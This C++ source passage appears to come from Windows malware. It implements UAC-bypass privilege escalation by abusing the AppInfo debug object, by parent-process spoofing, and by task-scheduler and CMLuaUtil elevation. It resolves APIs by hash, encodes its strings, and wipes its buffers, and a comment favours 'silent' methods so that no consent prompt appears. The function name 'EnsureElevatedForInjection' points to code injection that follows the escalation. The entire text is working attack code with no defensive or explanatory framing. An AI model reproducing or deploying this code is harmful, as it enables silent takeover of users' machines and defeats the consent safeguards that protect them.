bool CreateProcessFromParent(HANDLE parentProcess, wchar_t* commandLine) {
    const auto getProcessHeap =
        Api<decltype(&GetProcessHeap)>(H_GetProcessHeap);
    const auto heapAlloc = Api<decltype(&HeapAlloc)>(H_HeapAlloc);
    const auto heapFree = Api<decltype(&HeapFree)>(H_HeapFree);
    const auto initializeAttributeList =
        Api<decltype(&InitializeProcThreadAttributeList)>(
            H_InitializeProcThreadAttributeList);
    const auto updateAttribute =
        Api<decltype(&UpdateProcThreadAttribute)>(
            H_UpdateProcThreadAttribute);
    const auto deleteAttributeList =
        Api<decltype(&DeleteProcThreadAttributeList)>(
            H_DeleteProcThreadAttributeList);
    const auto createProcess =
        Api<decltype(&CreateProcessW)>(H_CreateProcessW);
    const auto closeHandle = Api<decltype(&CloseHandle)>(H_CloseHandle);

    if (getProcessHeap == nullptr ||
        heapAlloc == nullptr ||
        heapFree == nullptr ||
        initializeAttributeList == nullptr ||
        updateAttribute == nullptr ||
        deleteAttributeList == nullptr ||
        createProcess == nullptr ||
        closeHandle == nullptr) {
        return false;
    }

    SIZE_T attributeBytes = 0;
    initializeAttributeList(nullptr, 1, 0, &attributeBytes);
    if (attributeBytes == 0) {
        return false;
    }

    STARTUPINFOEXW startup{};
    startup.StartupInfo.cb = sizeof(startup);
    startup.lpAttributeList = static_cast<LPPROC_THREAD_ATTRIBUTE_LIST>(
        heapAlloc(getProcessHeap(), 0, attributeBytes));
    if (startup.lpAttributeList == nullptr) {
        return false;
    }

    bool succeeded = false;
    if (initializeAttributeList(
            startup.lpAttributeList,
            1,
            0,
            &attributeBytes)) {
        if (updateAttribute(
                startup.lpAttributeList,
                0,
                PROC_THREAD_ATTRIBUTE_PARENT_PROCESS,
                &parentProcess,
                sizeof(parentProcess),
                nullptr,
                nullptr)) {
            startup.StartupInfo.dwFlags = STARTF_USESHOWWINDOW;
            startup.StartupInfo.wShowWindow = SW_SHOW;

            PROCESS_INFORMATION process{};
            if (createProcess(
                    nullptr,
                    commandLine,
                    nullptr,
                    nullptr,
                    FALSE,
                    CREATE_UNICODE_ENVIRONMENT |
                        EXTENDED_STARTUPINFO_PRESENT |
                        CREATE_NEW_CONSOLE,
                    nullptr,
                    nullptr,
                    reinterpret_cast<LPSTARTUPINFOW>(&startup),
                    &process)) {
                closeHandle(process.hThread);
                closeHandle(process.hProcess);
                succeeded = true;
            }
        }

        deleteAttributeList(startup.lpAttributeList);
    }

    heapFree(getProcessHeap(), 0, startup.lpAttributeList);
    return succeeded;
}

bool TryAppInfoElevation(wchar_t* payloadCommandLine) {
    const auto getSystemDirectory =
        Api<decltype(&GetSystemDirectoryW)>(H_GetSystemDirectoryW);
    const auto getProcessHeap =
        Api<decltype(&GetProcessHeap)>(H_GetProcessHeap);
    const auto closeHandle = Api<decltype(&CloseHandle)>(H_CloseHandle);
    const auto terminateProcess =
        Api<decltype(&TerminateProcess)>(H_TerminateProcess);
    const auto waitForDebugEvent =
        Api<decltype(&WaitForDebugEvent)>(H_WaitForDebugEvent);
    const auto continueDebugEvent =
        Api<decltype(&ContinueDebugEvent)>(H_ContinueDebugEvent);
    const auto sleep = Api<decltype(&Sleep)>(H_Sleep);
    const auto queryProcess =
        Api<NtQueryInformationProcessFn>(H_NtQueryInformationProcess);
    const auto removeProcessDebug =
        Api<NtRemoveProcessDebugFn>(H_NtRemoveProcessDebug);
    const auto duplicateObject =
        Api<NtDuplicateObjectFn>(H_NtDuplicateObject);
    const auto setThreadDebugObject =
        Api<DbgUiSetThreadDebugObjectFn>(H_DbgUiSetThreadDebugObject);
    const auto getCurrentProcess =
        Api<decltype(&GetCurrentProcess)>(H_GetCurrentProcess);

    if (getSystemDirectory == nullptr ||
        getProcessHeap == nullptr ||
        closeHandle == nullptr ||
        terminateProcess == nullptr ||
        waitForDebugEvent == nullptr ||
        continueDebugEvent == nullptr ||
        sleep == nullptr ||
        queryProcess == nullptr ||
        removeProcessDebug == nullptr ||
        duplicateObject == nullptr ||
        setThreadDebugObject == nullptr ||
        getCurrentProcess == nullptr) {
        DEBUG_ERROR("stage=uac_method method=59 result=api_missing\n");
        return false;
    }

    (void)getProcessHeap;
    wchar_t systemDirectory[MAX_PATH]{};
    wchar_t victimPath[MAX_PATH * 2]{};
    wchar_t victimName[32]{};
    getSystemDirectory(systemDirectory, MAX_PATH);

    HANDLE debugObject = nullptr;
    HANDLE debugProcess = nullptr;
    HANDLE duplicatedProcess = nullptr;
    PROCESS_INFORMATION brokerProcess{};
    DEBUG_EVENT debugEvent{};
    bool debugObjectSelected = false;
    bool brokerRunning = false;
    bool succeeded = false;

    kWinVer.Decode(victimName);
    swprintf_s(
        victimPath,
        L"%s\\%s",
        systemDirectory,
        victimName);
    if (!LaunchAdminProcess(
            victimPath,
            0,
            CREATE_UNICODE_ENVIRONMENT | DEBUG_PROCESS,
            systemDirectory,
            &brokerProcess)) {
        goto cleanup;
    }

    if (!NT_SUCCESS(queryProcess(
            brokerProcess.hProcess,
            kProcessDebugObjectHandle,
            &debugObject,
            sizeof(debugObject),
            nullptr))) {
        terminateProcess(brokerProcess.hProcess, 0);
        closeHandle(brokerProcess.hThread);
        closeHandle(brokerProcess.hProcess);
        goto cleanup;
    }

    removeProcessDebug(brokerProcess.hProcess, debugObject);
    terminateProcess(brokerProcess.hProcess, 0);
    closeHandle(brokerProcess.hThread);
    closeHandle(brokerProcess.hProcess);
    brokerProcess.hProcess = nullptr;
    brokerProcess.hThread = nullptr;

    kCompDefaults.Decode(victimName);
    swprintf_s(
        victimPath,
        L"%s\\%s",
        systemDirectory,
        victimName);
    if (!LaunchAdminProcess(
            victimPath,
            1,
            CREATE_UNICODE_ENVIRONMENT | DEBUG_PROCESS,
            systemDirectory,
            &brokerProcess)) {
        goto cleanup;
    }
    brokerRunning = true;

    setThreadDebugObject(debugObject);
    debugObjectSelected = true;

    while (waitForDebugEvent(&debugEvent, INFINITE)) {
        if (debugEvent.dwDebugEventCode == CREATE_PROCESS_DEBUG_EVENT) {
            debugProcess = debugEvent.u.CreateProcessInfo.hProcess;
            break;
        }
        continueDebugEvent(
            debugEvent.dwProcessId,
            debugEvent.dwThreadId,
            DBG_CONTINUE);
    }

    if (debugProcess == nullptr) {
        goto cleanup;
    }

    if (!NT_SUCCESS(duplicateObject(
            debugProcess,
            getCurrentProcess(),
            getCurrentProcess(),
            &duplicatedProcess,
            PROCESS_ALL_ACCESS,
            0,
            0))) {
        goto cleanup;
    }

    if (!CreateProcessFromParent(duplicatedProcess, payloadCommandLine)) {
        goto cleanup;
    }

    sleep(3000);
    succeeded = true;

cleanup:
    if (debugObjectSelected) {
        setThreadDebugObject(nullptr);
    }
    if (debugObject != nullptr) {
        closeHandle(debugObject);
    }
    if (duplicatedProcess != nullptr) {
        closeHandle(duplicatedProcess);
    }
    if (brokerRunning) {
        if (brokerProcess.hProcess != nullptr) {
            terminateProcess(brokerProcess.hProcess, 0);
            closeHandle(brokerProcess.hProcess);
        }
        if (brokerProcess.hThread != nullptr) {
            closeHandle(brokerProcess.hThread);
        }
    }

    SecureWipe(systemDirectory);
    SecureWipe(victimPath);
    SecureWipe(victimName);
    DEBUG_LOG(
        "stage=uac_method method=59 result=",
        succeeded ? "ok" : "failed",
        '\n');
    return succeeded;
}

#endif

}  // namespace

#if defined(_M_X64)
extern "C" void* __RPC_USER MIDL_user_allocate(size_t size) {
    const auto heapAlloc = Api<decltype(&HeapAlloc)>(H_HeapAlloc);
    const auto getProcessHeap =
        Api<decltype(&GetProcessHeap)>(H_GetProcessHeap);
    if (heapAlloc == nullptr || getProcessHeap == nullptr) {
        return nullptr;
    }
    return heapAlloc(getProcessHeap(), 0, size);
}

extern "C" void __RPC_USER MIDL_user_free(void* buffer) {
    const auto heapFree = Api<decltype(&HeapFree)>(H_HeapFree);
    const auto getProcessHeap =
        Api<decltype(&GetProcessHeap)>(H_GetProcessHeap);
    if (buffer != nullptr && heapFree != nullptr && getProcessHeap != nullptr) {
        heapFree(getProcessHeap(), 0, buffer);
    }
}
#endif

ElevationResult EnsureElevatedForInjection(const wchar_t* forwardedParameters) {
    const DWORD forcedMethod = ReadForcedUacMethod();
    const bool elevated = IsCurrentProcessElevated();
    const TOKEN_ELEVATION_TYPE elevationType = QueryElevationType();
    const DWORD enableLua = QueryPolicyDword(kEnableLuaValue, 1);
    const DWORD consent = QueryPolicyDword(kConsentValue, kConsentDefault);
    DEBUG_LOG(
        "stage=elevation_begin elevated=",
        elevated ? 1 : 0,
        " type=",
        static_cast<int>(elevationType),
        " lua=",
        enableLua,
        " consent=",
        consent,
        " forced=",
        forcedMethod,
        '\n');

    if (elevated) {
        return ElevationResult::AlreadyElevated;
    }

    if (elevationType != TokenElevationTypeLimited) {
        return ElevationResult::Failed;
    }

    if (enableLua == 0) {
        return ElevationResult::Failed;
    }

    wchar_t executablePath[MAX_PATH * 2]{};
    wchar_t quotedCommandLine[MAX_PATH * 4]{};
    wchar_t handoffCommandLine[MAX_PATH * 8]{};
    wchar_t elevationParameters[MAX_PATH * 6]{};
    if (!GetCurrentExecutable(executablePath) ||
        !BuildQuotedExecutable(quotedCommandLine)) {
        return ElevationResult::Failed;
    }

    const wchar_t* forwarded = forwardedParameters == nullptr
        ? L""
        : forwardedParameters;
    const int parameterLength = *forwarded == L'\0'
        ? swprintf_s(elevationParameters, L"--elevated-instance")
        : swprintf_s(
            elevationParameters,
            L" %s --elevated-instance",
            forwarded);
    const int handoffLength = swprintf_s(
        handoffCommandLine,
        L"%s%s",
        std::wcschr(executablePath, L' ') == nullptr
            ? executablePath
            : quotedCommandLine,
        elevationParameters);
    if (parameterLength <= 0 || handoffLength <= 0) {
        SecureWipe(elevationParameters);
        return ElevationResult::Failed;
    }

    const DWORD build = QueryBuildNumber();
    DEBUG_LOG("stage=build number=", build, '\n');

    const auto coInitialize =
        Api<decltype(&CoInitializeEx)>(H_CoInitializeEx);
    const auto coUninitialize =
        Api<decltype(&CoUninitialize)>(H_CoUninitialize);

    bool comInitialized = false;
    if (coInitialize != nullptr) {
        const HRESULT initializeResult = coInitialize(
            nullptr,
            COINIT_APARTMENTTHREADED | COINIT_DISABLE_OLE1DDE);
        comInitialized = SUCCEEDED(initializeResult);
    }

    const DWORD instancesBefore = CountInstancesOfImage(executablePath);

    bool relaunched = false;
    if (forcedMethod == 34) {
        relaunched = TryTaskSchedulerElevation(handoffCommandLine);
    } else if (forcedMethod == 41) {
        relaunched = TryCmluaElevation(executablePath, elevationParameters);
#if defined(_M_X64)
    } else if (forcedMethod == 59) {
        relaunched = TryAppInfoElevation(handoffCommandLine);
#else
    } else if (forcedMethod == 59) {
        DEBUG_ERROR("stage=uac_method method=59 result=unsupported\n");
#endif
    } else {
        // Silent carriers only, task engine first: the CMLuaUtil bind is the
        // one that pops a consent dialog on policies other than "elevate
        // without prompting", so it must not be the first attempt.
        relaunched = TryTaskSchedulerElevation(handoffCommandLine);
#if defined(_M_X64)
        if (!relaunched) {
            relaunched = TryAppInfoElevation(handoffCommandLine);
        }
#endif
        if (!relaunched) {
            relaunched = TryCmluaElevation(executablePath, elevationParameters);
        }
    }

    if (relaunched) {
        const bool confirmed = WaitForNewInstance(executablePath, instancesBefore, 15000);
        DEBUG_LOG(
            "stage=elevation_verify result=",
            confirmed ? "ok" : "no_child",
            '\n');
        relaunched = confirmed;
    }

    if (comInitialized && coUninitialize != nullptr) {
        coUninitialize();
    }

    SecureWipe(executablePath);
    SecureWipe(quotedCommandLine);
    SecureWipe(elevationParameters);
    DEBUG_LOG(
        "stage=elevation_end result=",
        relaunched ? "relaunched" : "failed",
        '\n');
    return relaunched ? ElevationResult::RelaunchedElevated : ElevationResult::Failed;
}
